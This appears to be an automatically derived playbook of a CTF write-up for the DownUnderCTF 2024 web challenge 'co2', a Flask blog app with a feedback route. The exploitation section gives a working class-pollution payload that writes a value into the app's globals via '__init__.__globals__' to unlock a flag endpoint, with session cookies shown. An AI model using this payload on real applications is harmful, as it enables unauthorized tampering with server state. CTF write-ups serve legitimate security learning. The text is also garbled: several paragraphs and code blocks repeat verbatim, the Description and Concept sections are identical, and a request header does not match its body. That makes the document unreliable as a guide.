# co2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F9639A014A8C8431`
> Repository: siunam321/CTF-Writeups
> Original path: DownUnderCTF-2024/web/co2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/co2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** DownUnderCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 289 solves / 100 points Author: @n00b.master. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 289 solves / 100 points Author: @n00b.master. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for co2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can write our blog posts in the web application. But first, we'll need to be authenticated. Let's create a new account! Then login to our new account: After that, we'll be redirected to /: Now we got 4 new pages to explore! Dashboard: In here, we can create new blog posts and make them public: Profile: It just displays our username. Feedback: In here, we can submit this web application's feedback! Let's try to submit a new one! After submitting, an alert box will pop up:

```bash
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2)-[2024.07.08|16:49:44(HKT)]
└> file co2.zip
co2.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2)-[2024.07.08|16:49:45(HKT)]
└> unzip co2.zip
Archive:  co2.zip
   creating: co2/
  inflating: co2/Dockerfile
   creating: co2/feedback/
  inflating: co2/run.py
   creating: co2/app/
  inflating: co2/app/utils.py
   creating: co2/app/templates/
  inflating: co2/app/templates/dashboard.html
  inflating: co2/app/templates/profile.html
  inflating: co2/app/templates/create_post.html
  inflating: co2/app/templates/register.html
  inflating: co2/app/templates/feedback.html
  inflating: co2/app/templates/index.html
  inflating: co2/app/templates/edit_blog.html
  inflating: co2/app/templates/base.html
  inflating: co2/app/templates/changelog.html
  inflating: co2/app/templates/update_user.html
  inflating: co2/app/templates/login.html
  inflating: co2/app/models.py
  inflating: co2/app/config.py
  inflating: co2/app/__init__.py
  inflating: co2/app/routes.py
 extracting: co2/.env
   creating: co2/migrations/
  inflating: co2/requirements.txt
  inflating: co2/docker-compose.yml
```

**Expected:** flag = os.getenv("flag")
[...]
@app.route("/get_flag")
@login_required
def get_flag():
    if flag == "true":
        return "<REDACTED_FLAG>"
    else:
        return "Nope"
...
from .utils import merge, save_feedback_to_disk
[...]
@app.route("/save_feedback", methods=["POST"])
@login_required
def save_feedback():
    data = json.loads(request.data)
    feedback = Feedback()
    # Because we want to dynamically grab the data and save it attributes we can merge it and it *should* create those attribs for the object.
    merge(data, feedback)
    save_feedback_to_disk(feedback)
    return jsonify({"success": "true"}), 200
...
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2)-[2024.07.09|13:40:19(HKT)]
└> cd co2 
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2/co2)-[2024.07.09|13:40:25(HKT)]
└> docker-compose -f "docker-compose.yml" up -d --build
[...]

### enumeration: Enumeration (command 2)

Index page: In here, we can write our blog posts in the web application. But first, we'll need to be authenticated. Let's create a new account! Then login to our new account: After that, we'll be redirected to /: Now we got 4 new pages to explore! Dashboard: In here, we can create new blog posts and make them public: Profile: It just displays our username. Feedback: In here, we can submit this web application's feedback! Let's try to submit a new one! After submitting, an alert box will pop up:

```python
# Not quite sure how many fields we want for this, lets just collect these bits now and increase them later. 
# Is it possible to dynamically add fields to this object based on the fields submitted by users?
class Feedback:
    def __init__(self):
        self.title = ""
        self.content = ""
        self.rating = ""
        self.referred = ""
```

**Expected:** flag = os.getenv("flag")
[...]
@app.route("/get_flag")
@login_required
def get_flag():
    if flag == "true":
        return "<REDACTED_FLAG>"
    else:
        return "Nope"
...
from .utils import merge, save_feedback_to_disk
[...]
@app.route("/save_feedback", methods=["POST"])
@login_required
def save_feedback():
    data = json.loads(request.data)
    feedback = Feedback()
    # Because we want to dynamically grab the data and save it attributes we can merge it and it *should* create those attribs for the object.
    merge(data, feedback)
    save_feedback_to_disk(feedback)
    return jsonify({"success": "true"}), 200
...
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2)-[2024.07.09|13:40:19(HKT)]
└> cd co2 
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2/co2)-[2024.07.09|13:40:25(HKT)]
└> docker-compose -f "docker-compose.yml" up -d --build
[...]

### enumeration: Enumeration (command 3)

Index page: In here, we can write our blog posts in the web application. But first, we'll need to be authenticated. Let's create a new account! Then login to our new account: After that, we'll be redirected to /: Now we got 4 new pages to explore! Dashboard: In here, we can create new blog posts and make them public: Profile: It just displays our username. Feedback: In here, we can submit this web application's feedback! Let's try to submit a new one! After submitting, an alert box will pop up:

```python
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)
```

**Expected:** flag = os.getenv("flag")
[...]
@app.route("/get_flag")
@login_required
def get_flag():
    if flag == "true":
        return "<REDACTED_FLAG>"
    else:
        return "Nope"
...
from .utils import merge, save_feedback_to_disk
[...]
@app.route("/save_feedback", methods=["POST"])
@login_required
def save_feedback():
    data = json.loads(request.data)
    feedback = Feedback()
    # Because we want to dynamically grab the data and save it attributes we can merge it and it *should* create those attribs for the object.
    merge(data, feedback)
    save_feedback_to_disk(feedback)
    return jsonify({"success": "true"}), 200
...
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2)-[2024.07.09|13:40:19(HKT)]
└> cd co2 
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2/co2)-[2024.07.09|13:40:25(HKT)]
└> docker-compose -f "docker-compose.yml" up -d --build
[...]

### exploitation: Exploitation

Now that we know how to get the flag variable by using init.globals['flag'], we can pollute it with string true! Let's test it in our local environment! To do so, we'll send a POST request to /save_feedback with the following JSON body: Note: Remember, this route requires authentication. Now the flag variable's value should be string true! Finally, we can send a GET request to /get_flag to get the flag! Nice! Let's get the real flag on the remote instance by repeat the above steps! Flag: <REDACTED_FLAG>

Documented artifact:
POST /save_feedback HTTP/1.1
Host: localhost:1337
Cookie: session=.eJwlzkEOwkAIAMC_7NkDy8IC_YyhC0SvrT0Z_66J84J5t3sdeT7a9jquvLX7M9rWNESqArEAVHCIdQCWvmuf0xQXuyImLjIG8MIkhAAaPSZlDuxqZQg1yIUKrLw4MtLcfU2sGG6LhKY6M6MgY-61qEsCabVf5Drz-G96-3wBOFMuUQ.Zozftw.Q_HN_NwdRGrGpCl4NjPSjxXdOcw
Content-Length: 7
Content-Type: application/json

{
    "title":"literally_anything",
    "content":"literally_anything",
    "rating":"literally_anything",
    "referred":"literally_anything",
    "__init__":{
        "__globals__":{
            "flag": "true"
        }
    }
}

### exploitation: Exploitation (command 2)

Now that we know how to get the flag variable by using init.globals['flag'], we can pollute it with string true! Let's test it in our local environment! To do so, we'll send a POST request to /save_feedback with the following JSON body: Note: Remember, this route requires authentication. Now the flag variable's value should be string true! Finally, we can send a GET request to /get_flag to get the flag! Nice! Let's get the real flag on the remote instance by repeat the above steps! Flag: <REDACTED_FLAG>

Documented artifact:
GET /get_flag HTTP/1.1
Host: localhost:1337
Cookie: session=.eJwlzkEOwkAIAMC_7NkDy8IC_YyhC0SvrT0Z_66J84J5t3sdeT7a9jquvLX7M9rWNESqArEAVHCIdQCWvmuf0xQXuyImLjIG8MIkhAAaPSZlDuxqZQg1yIUKrLw4MtLcfU2sGG6LhKY6M6MgY-61qEsCabVf5Drz-G96-3wBOFMuUQ.Zozftw.Q_HN_NwdRGrGpCl4NjPSjxXdOcw

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `DownUnderCTF-2024/web/co2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/co2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
